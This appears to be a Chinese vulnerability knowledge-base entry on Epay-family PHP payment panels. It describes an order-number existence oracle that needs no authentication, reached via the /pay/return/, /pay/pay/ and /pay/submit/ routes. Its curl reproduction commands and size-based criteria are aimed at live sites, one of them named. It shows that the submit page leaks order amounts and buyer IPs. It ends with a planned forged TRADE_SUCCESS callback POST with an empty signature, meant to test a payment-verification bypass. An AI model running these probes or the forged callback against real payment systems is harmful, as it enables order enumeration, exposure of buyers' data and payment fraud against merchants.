# Epay /pay/pay/{trade_no}/ + /pay/return/{trade_no}/ 零鉴权订单存在性 oracle
（附：/pay/submit/{trade_no}/ 回显逐单独立 notify_url / return_url 回调拓扑）

## 前置
- 目标为 Epay/彩虹易支付系 PHP 面板，根目录存在 `/pay/` 路由与插件分发层。
- 零账号 / 零 Cookie / 零 Authorization / 零签名 / 零 Referer。
- 一个用于比对的"肯定不存在"的单号（如 `2099123123595999999`）；**不需要**真实存在的单号，靠错误文案分叉即可。
- 通道：`curl -sk --noproxy '*'` 直连；串行 ≥1.5s；只做点值抽样，禁止区间枚举。
- **动手前先标定该站的自定义 404 基线**（本例 `2020B` / `sha256 aad9a319...`）。本族站点对未部署路径一律返回 200 + 2020B 自定义 404 页，**不能用状态码判"不存在"**。

## 复现
```bash
H='https://<pay-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -sk -m 20 -A "$UA" -w '\n[%{http_code} %{size_download}B]\n')

# 0) 404 基线（必做）：任取若干从未部署的路径，确认落同一字节数/哈希
for p in /gold.php /cashier.php /paypage/wxtrans.php /user/ajax.php?act=sysinfo /admin/ /admin/login.php; do
  curl "${C[@]}" "$H$p" -o /dev/null
done
#   期望全部 200 + 2020B（同 sha256）；这就是"未部署"的判据

# 1) 插件名分发旁证（错误文案里带出插件名 = 路由已解析到插件层）
curl "${C[@]}" "$H/pay/pay/alipay/<不存在的单号>/"
#   期望 1840B，文案形如「支付插件方法不存在:pay」

# 2) 主判据 A：任意（不存在的）单号打 /pay/pay/{trade_no}/
curl "${C[@]}" "$H/pay/pay/<任意19位数字>/"
#   期望 200 / 1837B / 文案「支付插件方法不存在:pay」→ 走到插件分发层即返回，未查库

# 3) 主判据 B：/pay/return/{trade_no}/ 单号存在性分叉
curl "${C[@]}" "$H/pay/return/<肯定不存在的单号>/"
#   期望 200 / 1869B /「该订单号不存在，请返回来源地重新发起请求！」
curl "${C[@]}" "$H/pay/return/<真实单号>/"
#   期望 200 / 1833B /「支付宝返回验证失败」← 已查库命中订单，进入验签分支
```

## 判据
- **成立（存在性 oracle）**：`/pay/return/{trade_no}/` 出现两档**字节数与文案都可分**的响应：
  - 不存在 → 1869B「该订单号不存在…」
  - 存在 → 1833B「支付宝返回验证失败」（未带支付宝回调参数，属正常验签失败，不是缺陷）
  二者差 36B，且文案语义完全区分 → 单号是否存在可直接读出。
- **插件分发旁证**：`/pay/pay/{任意值}/` 恒定 1837B「支付插件方法不存在:pay」，与 `/pay/pay/alipay/<单号>/` 的 1840B 成对照，说明路径被解析、只是 `pay` 这个"插件名"不在支持列表里。
- **必须排除"自定义 404 兜底"**：所有 2020B / `sha256 aad9a319...` 的响应都是"未部署"，不是业务响应；本 oracle 的三档必须**同时偏离**该基线。
- **边界**：单号格式为 19 位数字（时间戳型，如 `2026111208103471884`），可枚举但**不可穷举**；本缺陷只泄露"存在与否"，不泄露金额/买家信息（那是 `gold.php`/`cashier.php` 的独立缺陷，见 kb#28127/#28152）。

## 影响
- 匿名者可判定任意 19 位单号是否为本平台真实订单 → 可用于确认订单号有效性、配合社工/客服流程、为后续对 `gold.php`/`cashier.php` 的读取做前置筛选。
- 定级 low（信息泄露，需先有候选单号）。

## 区别（重要，勿与既有条目混淆）
- kb#27582 也是 `/pay/pay/{trade_no}/`，但现象是**未捕获 PHP 异常把源码拼进错误页**（源码泄露）；本实例实测 `<?php` 出现次数为 **0**，该路径不适用。
- kb#28193 是同站 `fe.i6ls.com` 的**商户 ID 存在性** oracle（`/api.php` 37B/38B）；本条目是**订单号存在性**，维度不同。
- kb#28127（gold.php）、kb#28152（cashier.php）、kb#27992（paypage/wxtrans.php）均需另外的入口参数且返回订单字段，不是本 oracle。

## 常见假阴性 / 坑
1. **相信状态码**：本族未部署路径恒 200，必须用"字节数 + sha256 + 文案"三重判据，并先标定 2020B 基线。
2. 用真实存在的单号做负控：会得到 1833B，被误判"接口没查库"。必须先打一个肯定是伪的单号。
3. 单号位数/格式不对（少于 19 位）：可能落回格式校验分支，返回第三种文案，误判"无分叉"。
4. 走平台 mitm 代理：该域常 TLS EOF 或响应被改写 → 必须 `--noproxy '*'`。
5. 只打 `/pay/pay/` 就下结论"没有 oracle"：真正的存在性分叉在 `/pay/return/`。
6. 拿 `/pay/pay/{trade_no}/` 的 1837B 当"订单不存在"：它其实是"插件方法不存在"，与订单无关。
   （注：另一路实例确认 `/pay/pay/` 在**先查库后分发**的版本上，存在 1837B / 不存在 1869B 本身也是 oracle，见 kb#28226；按目标实测形态判读，两种实现都存在。）

## 回调拓扑：notify_url / return_url 是逐单独立路径（订单主键内嵌 URL 段）

零会话 `GET /pay/submit/{trade_no}/` → 200 / ~3534B 的支付宝 RSA2 表单页，隐藏字段逐字回吐：

```html
name='notify_url'  value='https://<pay-host>/pay/notify/{trade_no}/'
name='return_url'  value='https://<pay-host>/pay/return/{trade_no}/'
name='app_id'      value='<平台支付宝应用ID>'
name='sign_type'   value='RSA2'
name='alipay_sdk'  value='alipay-sdk-PHP-4.11.14.ALL'
name='method'      value='alipay.trade.page.pay'
name='biz_content' value='{"out_trade_no":"{trade_no}","total_amount":"1001.00","subject":"自定义金额付款",
                           "time_expire":"2026-11-12 10:10:49","business_params":{"mc_create_trade_ip":"<建单源IP>"},
                           "product_code":"FAST_INSTANT_TRADE_PAY"}'
```

要点：
- 回调地址**不是单一固定 URL**，而是逐单派生（`/pay/notify/{trade_no}/`、`/pay/return/{trade_no}/`）。任何持有 trade_no 的匿名者都能直接推出该单的异步回调与同步回跳路径，无需任何凭据。
- 同一页还回吐该单 `total_amount`、`subject`、`time_expire` 与 `mc_create_trade_ip` → 匿名读金额/建单源 IP（属 submit 页的信息暴露，不是 oracle 本身）。
- 单号格式 `YYYYMMDDHHMMSS + 5 位序号`（19 位数字）→ 已知日期秒窗即可定向推断候选单号，再叠加本 oracle 做有效性筛选。
- `/pay/submit/{trade_no}/` 自身也是第三档 oracle：存在 → 3534B 表单；不存在 → 1869B「该订单号不存在」。

## 验签强度：未测（禁止据此声称回调绕过）

本轮对 `/pay/notify/{trade_no}/` 的**活体请求为 0 发**（无响应样本）。因此：
- **不主张**「伪造 TRADE_SUCCESS 被受理」「验签可绕过」任何结论；`low` 定级仅基于路由结构与存在性分层。
- 下一轮验证顺序（只打自建 testpay 单，避免污染真实订单）：
  1. 自建单：`/user/test.php` + `act=testpay` 取自有 trade_no（或复用已知真实单，只读）。
  2. 基线：`GET /pay/notify/{trade_no}/` 空参 → 记录状态码/字节数（预期落「支付宝返回验证失败」类文案）。
  3. 伪造：`POST /pay/notify/{trade_no}/`，`Content-Type: application/x-www-form-urlencoded`，body `trade_status=TRADE_SUCCESS&out_trade_no={trade_no}&total_amount=0.01&sign=&sign_type=RSA2`。
  4. 判据：订单被置为已支付（用 `/pay/pay/`、`paypage/success.php` 或商户端回读）⇒ 验签缺失；返回验证失败 / 400 且订单状态不变 ⇒ 回调面销号（写 negative 条目）。
- **证伪条件（路由层，先做）**：`GET /pay/notify/{任意不存在 trade_no}/` 若返回本站 2020B 定制 404（`sha256 aad9a319...`），说明生产回调路由在 Caddy/边缘层未对外放行，本节的拓扑结论需降级为「仅存在于表单字段、外部不可达」。